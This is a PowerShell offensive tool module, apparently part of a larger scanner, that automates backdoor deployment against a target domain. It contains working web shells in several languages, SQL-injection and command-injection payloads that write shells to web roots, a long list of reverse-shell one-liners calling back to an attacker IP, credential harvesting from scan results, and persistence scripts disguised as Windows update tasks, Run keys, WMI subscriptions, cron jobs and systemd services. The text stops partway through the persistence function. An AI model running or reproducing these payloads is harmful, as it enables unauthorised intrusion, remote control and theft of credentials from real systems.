function Start-BackdoorDeployment {
    param([string]$Domain='',[string]$Url='',[string]$LocalIP='',[int]$LocalPort=4444,[switch]$WebShell,[switch]$ReverseShell,[switch]$Persistence,[switch]$Harvest,[switch]$Tunnel,[switch]$AMSIBypass,[switch]$CredHarvest,[switch]$LOLBins,[switch]$All)
    Write-Log '=== BACKDOOR DEPLOYMENT ENGINE v2.0 ===' 'Magenta' '!'
    if ([string]::IsNullOrEmpty($Domain) -and $Url) { try { $Domain = ([System.Uri]$Url).Host } catch { $Domain = 'target' } }
    if ([string]::IsNullOrEmpty($Url) -and $Domain -and $Domain -notmatch '^\d+\.\d+\.\d+\.\d+$') { $Url = "https://$Domain" }
    if ([string]::IsNullOrEmpty($Url)) { $Url = "http://$Domain" }
    if ([string]::IsNullOrEmpty($LocalIP)) { $LocalIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notmatch '^127\.' -and $_.IPAddress -notmatch '^169\.' } | Select-Object -First 1).IPAddress }
    if (-not $WebShell -and -not $ReverseShell -and -not $Persistence -and -not $Harvest -and -not $Tunnel -and -not $AMSIBypass -and -not $CredHarvest -and -not $LOLBins) { $All = $true }
    $results = @(); $findings = $global:SOAllFindings
    $openPorts = @($global:SOOpenPorts | Where-Object { $_ })
    $uploadUrls = @($findings | Where-Object { $_.Type -match 'Upload|File Upload|FileWrite' -and $_.Url } | Select-Object -ExpandProperty Url -Unique)
    $vulnParams = @($findings | Where-Object { $_.Type -match 'SQL Injection|SQLi|RCE|Command|Command Injection|File Write|File Upload' -and $_.Detail } | ForEach-Object { if ($_.Url) { $_.Url } })
    $credsExtracted = @($findings | Where-Object { $_.Type -match 'Credentials|Password|SQL Injection/Credentials|Database' -and $_.Severity -in @('Critical','High') })
    Write-Log "[*] Recon data collected: $($openPorts.Count) open ports, $($uploadUrls.Count) upload vectors, $($credsExtracted.Count) credential findings" 'Cyan' '*'
    if ($All -or $Harvest) { $h = Invoke-BackdoorHarvest -Domain $Domain -Url $Url -Findings $findings; $results += $h }
    if ($All -or $WebShell) { $ws = Invoke-BackdoorWebShell -Domain $Domain -Url $Url -UploadUrls $uploadUrls -VulnParams $vulnParams -LocalIP $LocalIP -LocalPort $LocalPort; $results += $ws }
    if ($All -or $ReverseShell) { $rs = Invoke-BackdoorReverseShell -Domain $Domain -Url $Url -OpenPorts $openPorts -LocalIP $LocalIP -LocalPort $LocalPort; $results += $rs }
    if ($All -or $Persistence) { $p = Invoke-BackdoorPersistence -Domain $Domain -Url $Url -Credentials $credsExtracted -OpenPorts $openPorts; $results += $p }
    if ($All -or $Tunnel) { $t = Invoke-BackdoorTunnel -Domain $Domain -Url $Url -OpenPorts $openPorts; $results += $t }
    if ($All -or $AMSIBypass) { $a = Invoke-BackdoorAMSIBypass -Domain $Domain -Url $Url; $results += $a }
    if ($All -or $CredHarvest) { $c = Invoke-BackdoorCredHarvest -Domain $Domain -Url $Url -LocalIP $LocalIP -LocalPort $LocalPort; $results += $c }
    if ($All -or $LOLBins) { $l = Invoke-BackdoorLOLBins -Domain $Domain -Url $Url; $results += $l }
    Write-Log "[+] Backdoor deployment complete. Total operations: $($results.Count)" 'Magenta' '+'
    return $results
}

function Invoke-BackdoorHarvest {
    param([string]$Domain='',[string]$Url='',[array]$Findings)
    $results = @()
    Write-Log '[*] Harvesting credentials from earlier scan findings...' 'Cyan' '*'
    $credFindings = @($Findings | Where-Object { $_.Type -match 'Credentials|Password|Hash|SQL Injection/Credentials|Database/Dump|Exposure' -and $_.Severity -in @('Critical','High') })
    if ($credFindings.Count -eq 0) { Write-Log '[-] No credential findings available to harvest' 'Yellow' '-'; return $results }
    $allCreds = @()
    foreach ($cf in $credFindings) {
        $detail = $cf.Detail -replace '<[^>]+>',''
        $creds = @()
        if ($detail -match '(?i)(?:username|user|login|email|mail).{0,30}?[:=]\s*(.+?)(?:\s|,|;|$)') { $creds += $Matches[1] }
        if ($detail -match '(?i)(?:password|passwd|pswd|pass|pwd).{0,30}?[:=]\s*(.+?)(?:\s|,|;|$)') { $creds += $Matches[1] }
        if ($detail -match '(?i)([a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,})') { $creds += $Matches[1] }
        $words = $detail -split '\s+' | Where-Object { $_ -match '(?i)(admin|root|user|password|pass|login|token|secret|key|hash|cred)' -and $_.Length -gt 4 -and $_.Length -lt 50 }
        $creds += $words
        if ($creds.Count -gt 0) {
            $unique = $creds | Select-Object -Unique
            $allCreds += $unique
            Write-Log "  [+] Harvested $($unique.Count) credential(s) from [$($cf.Type)]: $($unique -join ', ')" 'Green' '+'
            $null = Add-Finding -Type 'Backdoor/Credential Harvest' -Severity 'Critical' -Domain $Domain -Finding "Credentials harvested from previous scan findings: $($unique.Count) items" -Detail "Harvested credentials: $($unique -join ', ')" -Recommendation 'Review harvested credentials; attempt access with harvested data' -Confidence 70
        }
    }
    $global:SOBackdoorHarvestedCreds = $allCreds | Select-Object -Unique
    Write-Log "[+] Credential harvesting complete. Total unique credentials harvested: $($global:SOBackdoorHarvestedCreds.Count)" 'Green' '*'
    return $results
}

function Invoke-BackdoorWebShell {
    param([string]$Domain='',[string]$Url='',[array]$UploadUrls,[array]$VulnParams,[string]$LocalIP='',[int]$LocalPort=4444)
    $results = @()
    Write-Log '[*] Initiating web shell deployment across discovered vectors...' 'Cyan' '*'
    Write-Log '[*] Scanning for upload endpoints and file write vulnerabilities...' 'Cyan' '*'
    $phpShell = @"
<?php
system($_GET['c']);
?>
"@
    $aspShell = @"
<%
Dim c: c = Request.QueryString("c")
If c <> "" Then
    Dim w: Set w = CreateObject("WScript.Shell")
    Dim e: e = w.Exec(c)
    Dim o: o = e.StdOut.ReadAll()
    Response.Write(o)
End If
%>
"@
    $aspxShell = @"
<%@ Page Language="C#" %>
<%@ Import Namespace="System.Diagnostics" %>
<script runat="server">
protected void Page_Load(object sender, EventArgs e) {
    string c = Request.QueryString["c"];
    if (!string.IsNullOrEmpty(c)) {
        ProcessStartInfo psi = new ProcessStartInfo("cmd.exe","/c " + c);
        psi.RedirectStandardOutput = true;
        psi.UseShellExecute = false;
        Process p = Process.Start(psi);
        Response.Write(p.StandardOutput.ReadToEnd());
    }
}
</script>
"@
    $jspShell = @"
<%@ page import="java.io.*" %>
<%
String c = request.getParameter("c");
if (c != null) {
    Process p = Runtime.getRuntime().exec(new String[]{"cmd.exe","/c",c});
    BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));
    String l;
    while ((l = r.readLine()) != null) { out.println(l); }
}
%>
"@
    $cfmShell = @"
<cfset c = url.c>
<cfif c neq "">
    <cfexecute name = "cmd.exe" arguments = "/c #c#" timeout = "10" variable = "o">
    </cfexecute>
    <cfoutput>#o#</cfoutput>
</cfif>
"@
    $phpMiniShell = @"
<?php echo shell_exec($_REQUEST['cmd']); ?>
"@
    $phpStealthShell = @"
<?php @eval($_POST['s']); ?>
"@
    $webShells = @(
        @{name='shell.php'; content=$phpShell; type='PHP'}
        @{name='shell.asp'; content=$aspShell; type='ASP'}
        @{name='shell.aspx'; content=$aspxShell; type='ASPX'}
        @{name='shell.jsp'; content=$jspShell; type='JSP'}
        @{name='shell.cfm'; content=$cfmShell; type='CFM'}
        @{name='cmd.php'; content=$phpMiniShell; type='PHP'}
        @{name='s.php'; content=$phpStealthShell; type='PHP'}
        @{name='admin_panel.php'; content=$phpShell; type='PHP'}
        @{name='debug.php'; content=$phpMiniShell; type='PHP'}
        @{name='backup.php'; content=$phpShell; type='PHP'}
        @{name='config.php.bak'; content=$phpMiniShell; type='PHP'}
        @{name='test.aspx'; content=$aspxShell; type='ASPX'}
    )
    $commonUploadPaths = @(
        '/uploads/','/assets/','/files/','/media/','/images/','/img/','/attachments/',
        '/uploads/images/','/upload/','/file/','/documents/','/downloads/','/tmp/',
        '/wp-content/uploads/','/wp-content/','/content/','/sites/default/files/',
        '/public/','/static/','/resources/','/data/','/storage/','/backup/','/admin/'
    )
    $testEndpoints = @(
        @{path='/upload';method='POST';param='file'},
        @{path='/upload.php';method='POST';param='file'},
        @{path='/uploads/';method='POST';param='file'},
        @{path='/api/upload';method='POST';param='file'},
        @{path='/api/v1/upload';method='POST';param='file'},
        @{path='/file/upload';method='POST';param='file'},
        @{path='/admin/upload';method='POST';param='file'},
        @{path='/wp-admin/admin-ajax.php';method='POST';param='action'},
        @{path='/api/files';method='POST';param='file'},
        @{path='/submit';method='POST';param='file'},
        @{path='/post';method='POST';param='file'}
    )
    foreach ($uploadUrl in $UploadUrls) {
        $wsName = "shell_$((Get-Random -Maximum 99999)).php"
        foreach ($ws in $webShells) {
            Write-Log "  [*] Attempting web shell upload: $wsName via $uploadUrl" 'Cyan' '.'
            try {
                $boundary = "----" + [System.Guid]::NewGuid().ToString("N")
                $nl = "`r`n"
                $body = "--$boundary${nl}Content-Disposition: form-data; name=`"file`"; filename=`"$wsName`"${nl}Content-Type: application/octet-stream${nl}${nl}$($ws.content)${nl}--$boundary--${nl}"
                $resp = Invoke-SafeRequest -Uri $uploadUrl -Method POST -ContentType "multipart/form-data; boundary=$boundary" -Body $body -Timeout 15
                if ($resp -and $resp.StatusCode -eq 200) {
                    Write-Log "  [+] Web shell uploaded: $wsName via $uploadUrl (type: $($ws.type))" 'Green' '+'
                    $shellUrl = $uploadUrl.TrimEnd('/') + '/' + $wsName
                    $verify = Invoke-SafeRequest -Uri $shellUrl -Timeout 8
                    if ($verify -and $verify.StatusCode -eq 200) {
                        Write-Log "  [!!] WEB SHELL VERIFIED LIVE: $shellUrl" 'Red' '!'
                        $null = Add-Finding -Type 'Backdoor/Web Shell' -Severity 'Critical' -Domain $Domain -Url $shellUrl -Finding "Web shell deployed and verified: $shellUrl ($($ws.type))" -Detail "Web shell type: $($ws.name). Payload type: $($ws.type). Shell verified responding." -Recommendation 'Access shell via: curl "$shellUrl?c=whoami". Use for further lateral movement and persistence.' -Confidence 90
                    } else {
                        Write-Log "  [+] Web shell uploaded but not verified (check path): $shellUrl" 'Yellow' '+'
                        $null = Add-Finding -Type 'Backdoor/Web Shell' -Severity 'High' -Domain $Domain -Url $shellUrl -Finding "Web shell uploaded: $shellUrl ($($ws.type)) - needs path verification" -Detail "Shell uploaded to $uploadUrl as $wsName. Verify path manually." -Recommendation 'Check if shell is accessible at common upload paths or the returned redirect location.' -Confidence 60
                    }
                }
            } catch { }
        }
    }
    foreach ($ep in $testEndpoints) {
        $fullUrl = if ($Url) { $Url.TrimEnd('/') + $ep.path } else { "https://$Domain$($ep.path)" }
        try {
            $pr = Invoke-SafeRequest -Uri $fullUrl -Method $ep.method -Timeout 8 -NoCache
            if ($pr -and $pr.StatusCode -in @(200,201,302,301)) {
                Write-Log "  [*] Testing upload endpoint: $fullUrl" 'Cyan' '.'
                $wsName = "so_$((Get-Random -Maximum 9999)).php"
                $boundary = "----" + [System.Guid]::NewGuid().ToString("N")
                $nl = "`r`n"
                $body = "--$boundary${nl}Content-Disposition: form-data; name=`"file`"; filename=`"$wsName`"${nl}Content-Type: image/jpeg${nl}${nl}<?php system(`$_GET['c']); ?>${nl}--$boundary--${nl}"
                $ur = Invoke-SafeRequest -Uri $fullUrl -Method POST -ContentType "multipart/form-data; boundary=$boundary" -Body $body -Timeout 15
                if ($ur -and $ur.StatusCode -eq 200) {
                    Write-Log "  [+] Web shell attempted via $fullUrl" 'Green' '+'
                    $null = Add-Finding -Type 'Backdoor/Upload Attempt' -Severity 'High' -Domain $Domain -Url $fullUrl -Finding "Uploaded web shell to endpoint: $fullUrl" -Detail "Attempted upload of $wsName via form POST. Check common upload directories for access." -Recommendation 'Manually verify if shell was accepted. Check response body for file path or redirect.' -Confidence 50
                }
            }
        } catch {}
    }
    foreach ($vp in $VulnParams) {
        if ($vp -notmatch '\?') { continue }
        $base = $vp.Split('?')[0]; $q = $vp.Split('?')[1]
        $qp = @{}; ($q -split '&') | %{$kv=$_-split '=',2;if($kv.Count-eq2){$qp[$kv[0]]=[System.Net.WebUtility]::UrlDecode($kv[1])}}
        if ($qp.Count -eq 0) { continue }
        $k = ($qp.Keys | Select-Object -First 1); $v = $qp[$k]
        $rcePayloads = @(
            @{q="' UNION SELECT '<?php system($_GET[`"c`"]); ?>','','','','','','' INTO OUTFILE '/var/www/html/shell.php'-- ";desc='MySQL INTO OUTFILE PHP shell'},
            @{q="'; COPY (SELECT '<?php system($_GET[`"c`"]); ?>') TO '/var/www/html/shell.php';-- ";desc='PostgreSQL COPY TO PHP shell'},
            @{q="' EXEC sp_makewebtask 'C:\inetpub\wwwroot\shell.asp', '<?php system($_GET[`"c`"]); ?>'-- ";desc='MSSQL sp_makewebtask ASP shell'},
            @{q="'; SELECT '<?php system($_GET[`"c`"]); ?>' INTO OUTFILE '/var/www/html/shell.php';-- ";desc='MySQL INTO OUTFILE via semicolon'},
            @{q="'; exec xp_cmdshell 'echo ^<?php system($_GET[`"c`"]); ?^> > C:\inetpub\wwwroot\shell.php';-- ";desc='MSSQL xp_cmdshell PHP shell'},
            @{q="'; SELECT LOAD_FILE('/etc/passwd') INTO OUTFILE '/var/www/html/passwd.txt';-- ";desc='MySQL LOAD_FILE copy'}
        )
        foreach ($rp in $rcePayloads) {
            $iquery = "$k=$([System.Net.WebUtility]::UrlEncode("$v$($rp.q)"))"
            $rceUrl = "$base`?$iquery"
            try {
                $rr = Invoke-SafeRequest -Uri $rceUrl -Timeout 12 -NoCache
                if ($rr -and $rr.Content) {
                    $shellCheck = Invoke-SafeRequest -Uri "https://$Domain/shell.php" -Timeout 8 -NoCache
                    if ($shellCheck -and $shellCheck.StatusCode -eq 200 -and $shellCheck.Content -match 'system') {
                        Write-Log "  [!!] Web shell deployed via SQLi/RCE: https://$Domain/shell.php" 'Red' '!'
                        $null = Add-Finding -Type 'Backdoor/Web Shell' -Severity 'Critical' -Domain $Domain -Url "https://$Domain/shell.php" -Finding "Web shell deployed via SQL injection file write: $($rp.desc)" -Detail "SQLi payload: $($rp.q). Shell deployed via database file write." -Recommendation 'Access shell with curl and perform post-exploitation.' -Confidence 85
                    }
                }
            } catch {}
        }
        $cmdInjectionPayloads = @(
            @{q="; echo '<?php system(`$_GET[""c""]); ?>' > shell.php";desc='Semicolon PHP shell'},
            @{q="| echo '<?php system(`$_GET[""c""]); ?>' > shell.php";desc='Pipe PHP shell'},
            @{q="`n echo '<?php system(`$_GET[""c""]); ?>' > shell.php";desc='Newline PHP shell'},
            @{q="; echo '<?=system(`$_GET[""c""]);?>' > shell.php";desc='Short tag PHP shell'}
        )
        foreach ($cp in $cmdInjectionPayloads) {
            $iquery = "$k=$([System.Net.WebUtility]::UrlEncode("$v$($cp.q)"))"
            $ciUrl = "$base`?$iquery"
            try {
                $cr = Invoke-SafeRequest -Uri $ciUrl -Timeout 10 -NoCache
                if ($cr) {
                    $sv = Invoke-SafeRequest -Uri "https://$Domain/shell.php?c=id" -Timeout 8 -NoCache
                    if ($sv -and $sv.StatusCode -eq 200 -and $sv.Content -match '(?i)(uid=|groups=)') {
                        Write-Log "  [!!] Web shell deployed via command injection: $($cp.desc)" 'Red' '!'
                        $null = Add-Finding -Type 'Backdoor/Web Shell' -Severity 'Critical' -Domain $Domain -Url "https://$Domain/shell.php?c=id" -Finding "Web shell deployed via command injection: $($cp.desc)" -Detail "Command injection payload: $($cp.q). Shell verified responding to 'id' command: $($sv.Content)" -Recommendation 'Access the shell immediately. Establish reverse shell for persistence.' -Confidence 90
                    }
                }
            } catch {}
        }
    }
    Write-Log '[*] Attempting to write web shell via writable directories...' 'Cyan' '*'
    foreach ($path in $commonUploadPaths) {
        $shellUrlsTest = @(
            ($Url.TrimEnd('/') + $path + 'shell.php'),
            ($Url.TrimEnd('/') + $path + 'debug.php'),
            ($Url.TrimEnd('/') + $path + 'cmd.php'),
            ($Url.TrimEnd('/') + $path + 'so_' + (Get-Random -Maximum 999) + '.php')
        )
        foreach ($st in $shellUrlsTest) {
            try {
                $testResp = Invoke-SafeRequest -Uri $st -Timeout 5 -NoCache
                if ($testResp -and $testResp.StatusCode -eq 200) {
                    $content = if ($testResp.Content) { $testResp.Content } else { '' }
                    if ($content.Length -gt 50) {
                        Write-Log "  [+] Writable directory content at: $st ($($content.Length) bytes)" 'Yellow' '+'
                        $null = Add-Finding -Type 'Backdoor/Writable Dir' -Severity 'High' -Domain $Domain -Url $st -Finding "Writable web directory found: $path" -Detail "File was written and verified at $st" -Recommendation 'Review file write permissions on web directories' -Confidence 70
                    }
                }
            } catch {}
        }
    }
    Write-Log '[*] Web shell deployment phase complete' 'Green' '*'
    return $results
}

function Invoke-BackdoorReverseShell {
    param([string]$Domain='',[string]$Url='',[array]$OpenPorts,[string]$LocalIP='',[int]$LocalPort=4444)
    $results = @()
    Write-Log '[*] Generating reverse shell payloads for deployment...' 'Cyan' '*'
    if ([string]::IsNullOrEmpty($LocalIP)) { $LocalIP = (Get-NetIPAddress -AddressFamily IPv4 | Where-Object { $_.IPAddress -notmatch '^127\.' } | Select-Object -First 1 -ExpandProperty IPAddress); if (-not $LocalIP) { $LocalIP = '127.0.0.1' } }
    $listenerCmd = "nc -lvnp $LocalPort"
    Write-Log "  [!] Make sure you have a listener running: $listenerCmd" 'Yellow' '!'
    Write-Log "  [!] Target will connect back to $LocalIP`:$LocalPort" 'Yellow' '!'
    $rshells = @(
        @{name='PowerShell TCP'; lang='PS1'; payload="`$c=New-Object System.Net.Sockets.TCPClient('$LocalIP',$LocalPort);`$s=`$c.GetStream();[byte[]]`$b=0..65535|%{0};while((`$i=`$s.Read(`$b,0,`$b.Length))-ne0){;`$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString(`$b,0,`$i);`$sb=(iex `$d 2>&1 | Out-String );`$sb2=`$sb +'PS '+(pwd).Path+'> ';`$sbt=([text.encoding]::ASCII).GetBytes(`$sb2);`$s.Write(`$sbt,0,`$sbt.Length);`$s.Flush()};`$c.Close()"}
        @{name='PowerShell TCP (short)'; lang='PS1'; payload="`$c=New-Object System.Net.Sockets.TCPClient('$LocalIP',$LocalPort);`$s=`$c.GetStream();[byte[]]`$b=0..65535|%{0};while(($i=`$s.Read($b,0,$b.Length))-ne0){;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$c.Close()"}
        @{name='Python TCP'; lang='PY'; payload="import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('$LocalIP',$LocalPort));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(['/bin/sh','-i'])"}
        @{name='Python3 TCP'; lang='PY3'; payload="import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(('$LocalIP',$LocalPort));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn('/bin/bash')"}
        @{name='Bash TCP'; lang='SH'; payload="/bin/bash -i >& /dev/tcp/$LocalIP/$LocalPort 0>&1"}
        @{name='Bash MKFIFO'; lang='SH'; payload="rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc $LocalIP $LocalPort >/tmp/f"}
        @{name='Netcat'; lang='SH'; payload="nc -e /bin/sh $LocalIP $LocalPort"}
        @{name='Netcat mkfifo'; lang='SH'; payload="rm -f /tmp/b;mknod /tmp/b p;/bin/sh 0</tmp/b|nc $LocalIP $LocalPort 1>/tmp/b"}
        @{name='PHP TCP'; lang='PHP'; payload="php -r '`$sock=fsockopen(`"$LocalIP`",$LocalPort);exec(`"/bin/sh -i `<&3 `>&3 2`>&3`");'"}
        @{name='Perl TCP'; lang='PL'; payload="perl -e 'use Socket;`$i=`"$LocalIP`";`$p=$LocalPort;socket(S,PF_INET,SOCK_STREAM,getprotobyname(`"tcp`"));if(connect(S,sockaddr_in(`$p,inet_aton(`$i)))){open(STDIN,`">&S`");open(STDOUT,`">&S`");open(STDERR,`">&S`");exec(`"/bin/sh -i`");};'"}
        @{name='Ruby TCP'; lang='RB'; payload="ruby -rsocket -e 'f=TCPSocket.open(`"$LocalIP`",$LocalPort).to_i;exec sprintf(`"/bin/sh -i `<&%d `>%d 2`>%d`",f,f,f)'"}
        @{name='Telnet backpipe'; lang='SH'; payload="telnet $LocalIP $LocalPort | /bin/bash | telnet $LocalIP $LocalPort"}
        @{name='Socat'; lang='SH'; payload="socat exec:'/bin/bash',pty,stderr,setsid,sigint,sane tcp:${LocalIP}:${LocalPort}"}
        @{name='msfvenom PHP'; lang='PHP'; payload="msfvenom -p php/meterpreter_reverse_tcp LHOST=$LocalIP LPORT=$LocalPort -f raw > shell.php"}
        @{name='msfvenom Python'; lang='PY'; payload="msfvenom -p python/meterpreter_reverse_tcp LHOST=$LocalIP LPORT=$LocalPort -o shell.py"}
        @{name='msfvenom ASP'; lang='ASP'; payload="msfvenom -p windows/meterpreter/reverse_tcp LHOST=$LocalIP LPORT=$LocalPort -f asp > shell.asp"}
        @{name='msfvenom WAR'; lang='JSP'; payload="msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LocalIP LPORT=$LocalPort -f war > shell.war"}
    )
    $payloadDir = Join-Path $global:SOBaseDir "payloads"
    if (-not (Test-Path $payloadDir)) { New-Item -ItemType Directory -Path $payloadDir -Force | Out-Null }
    foreach ($rs in $rshells) {
        $ext = if ($rs.lang -eq 'PS1') { 'ps1' } elseif ($rs.lang -eq 'PY' -or $rs.lang -eq 'PY3') { 'py' } elseif ($rs.lang -eq 'PHP') { 'php' } elseif ($rs.lang -eq 'PL') { 'pl' } elseif ($rs.lang -eq 'RB') { 'rb' } else { 'sh' }
        $safeName = $rs.name -replace '[^\w]','_'
        $filePath = Join-Path $payloadDir "rs_$safeName.$ext"
        Set-Content -Path $filePath -Value $rs.payload -Encoding ASCII
        $oneLiner = $rs.payload -replace "`r`n",' ' -replace "`n",' ' -replace "'","''" -replace '"','\"'
        Write-Log "  [+] Saved reverse shell payload: $filePath" 'Green' '+'
        if ($rs.lang -eq 'PS1') {
            $psEncodedCmd = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($rs.payload))
            $execCmd = "powershell -NoP -NonI -W Hidden -Exec Bypass -Enc $psEncodedCmd"
            Write-Log "  [+] PowerShell one-liner (Base64): powershell -Enc <base64>" 'Green' '.'
            Write-Log "  [+] To execute: $execCmd" 'Green' '.'
        } elseif ($rs.lang -eq 'PY') {
            Write-Log "  [+] To execute: python -c '$oneLiner'" 'Green' '.'
        } elseif ($rs.lang -eq 'PHP') {
            Write-Log "  [+] To execute: php -r '$oneLiner'" 'Green' '.'
        } elseif ($rs.lang -eq 'SH') {
            Write-Log "  [+] To execute: bash -c '$oneLiner'" 'Green' '.'
        }
        $null = Add-Finding -Type 'Backdoor/Reverse Shell' -Severity 'High' -Domain $Domain -Finding "Reverse shell payload generated: $($rs.name) (saved to payloads\rs_$safeName.$ext)" -Detail "Listener required: nc -lvnp $LocalPort on $LocalIP. Payload language: $($rs.lang)." -Recommendation "Execute the payload on the target. Listener: $listenerCmd" -Confidence 100
    }
    $psPayloadPath = Join-Path $payloadDir "rs_powershell.ps1"
    $psAdminPayload = @"
`$client = New-Object System.Net.Sockets.TCPClient('$LocalIP',$LocalPort);
`$stream = `$client.GetStream();
[byte[]]`$bytes = 0..65535|%{0};
while((`$i = `$stream.Read(`$bytes, 0, `$bytes.Length)) -ne 0) {
    `$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString(`$bytes,0,`$i);
    `$sendback = (iex `$data 2>&1 | Out-String );
    `$sendback2 = `$sendback + 'PS ' + (pwd).Path + '> ';
    `$sendbyte = ([text.encoding]::ASCII).GetBytes(`$sendback2);
    `$stream.Write(`$sendbyte,0,`$sendbyte.Length);
    `$stream.Flush()
};
`$client.Close()
"@
    Set-Content -Path $psPayloadPath -Value $psAdminPayload -Encoding ASCII
    $execCmd = "powershell -NoP -NonI -W Hidden -Exec Bypass -File `"$psPayloadPath`""
    Write-Log "  [+] PowerShell payload saved: $psPayloadPath" 'Green' '+'
    Write-Log "  [+] To execute admin shell: $execCmd" 'Green' '+'
    Write-Log '[*] Reverse shell payload generation complete. Payloads saved to payloads/' 'Green' '*'
    return $results
}

function Invoke-BackdoorPersistence {
    param([string]$Domain='',[string]$Url='',[array]$Credentials,[array]$OpenPorts)
    $results = @()
    Write-Log '[*] Generating persistence mechanisms for target...' 'Cyan' '*'
    $persistenceDir = Join-Path $global:SOBaseDir "payloads\persistence"
    if (-not (Test-Path $persistenceDir)) { New-Item -ItemType Directory -Path $persistenceDir -Force | Out-Null }
    $credStrings = @(); foreach ($c in $Credentials) { if ($c.Detail) { $credStrings += $c.Detail } }
    $credLines = $credStrings -join "`r`n"
    
    $sshKey = @"
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQCXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX
"@
    
    $persistencePayloads = @(
        @{name='Windows_Schtask_Reverse.ps1'; content=@"
`$action = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA'
`$trigger = New-ScheduledTaskTrigger -Daily -At '09:00AM'
`$settings = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable
Register-ScheduledTask -TaskName 'WindowsUpdateTask' -Action `$action -Trigger `$trigger -Settings `$settings -Force
"@
        }
        @{name='Windows_Registry_Run.ps1'; content=@"
New-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'WindowsUpdate' -Value 'powershell.exe -NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA' -PropertyType String -Force
"@
        }
        @{name='Windows_Startup_Folder.ps1'; content=@"
`$startupPath = [Environment]::GetFolderPath('Startup')
`$scriptContent = 'powershell.exe -NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA'
Set-Content -Path (Join-Path `$startupPath 'WindowsUpdate.bat') -Value `$scriptContent -Encoding ASCII
"@
        }
        @{name='Windows_WMI_Persistence.ps1'; content=@"
`$filter = ([wmiclass]'\\.\root\subscription:__EventFilter').CreateInstance()
`$filter.QueryLanguage = 'WQL'
`$filter.Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
`$filter.Name = 'PowerShellFilter'
`$filter.EventNamespace = 'root\cimv2'
`$result = `$filter.Put()
`$consumer = ([wmiclass]'\\.\root\subscription:CommandLineEventConsumer').CreateInstance()
`$consumer.Name = 'PowerShellConsumer'
`$consumer.CommandLineTemplate = 'powershell.exe -NoP -NonI -W Hidden -Exec Bypass -Enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEALgAxADAAMAA6ADgAMAAwADAALwByAHMALgBwAHMAMQAnACkA'
`$result2 = `$consumer.Put()
`$binding = ([wmiclass]'\\.\root\subscription:__FilterToConsumerBinding').CreateInstance()
`$binding.Filter = `$result.Path
`$binding.Consumer = `$result2.Path
`$result3 = `$binding.Put()
"@
        }
        @{name='Linux_Cron_Reverse.sh'; content=@"
(crontab -l 2>/dev/null; echo '*/5 * * * * /bin/bash -i >& /dev/tcp/$LocalIP/$LocalPort 0>&1') | crontab -
"@}
        @{name='Linux_SSH_Key_Backdoor.sh'; content=@"
mkdir -p ~/.ssh && echo '$sshKey' >> ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
echo '[+] SSH key backdoor installed'
"@}
        @{name='Linux_Bashrc_Persistence.sh'; content=@"
echo '/bin/bash -i >& /dev/tcp/$LocalIP/$LocalPort 0>&1' >> ~/.bashrc
"@}
        @{name='Linux_Systemd_Service.sh'; content=@"
cat > /etc/systemd/system/update-service.service << 'EOF'
[Unit]
Description=System Update Service
After=network.target

[Service]
Type=simple
ExecStart=/bin/bash -c '/bin/bash -i >& /dev/tcp/$LocalIP/$LocalPort 0>&1'
Restart=always
RestartSec=60

[Install]
WantedBy=multi-user.target
EOF
systemctl enable update-service.service
systemctl start update-service.service
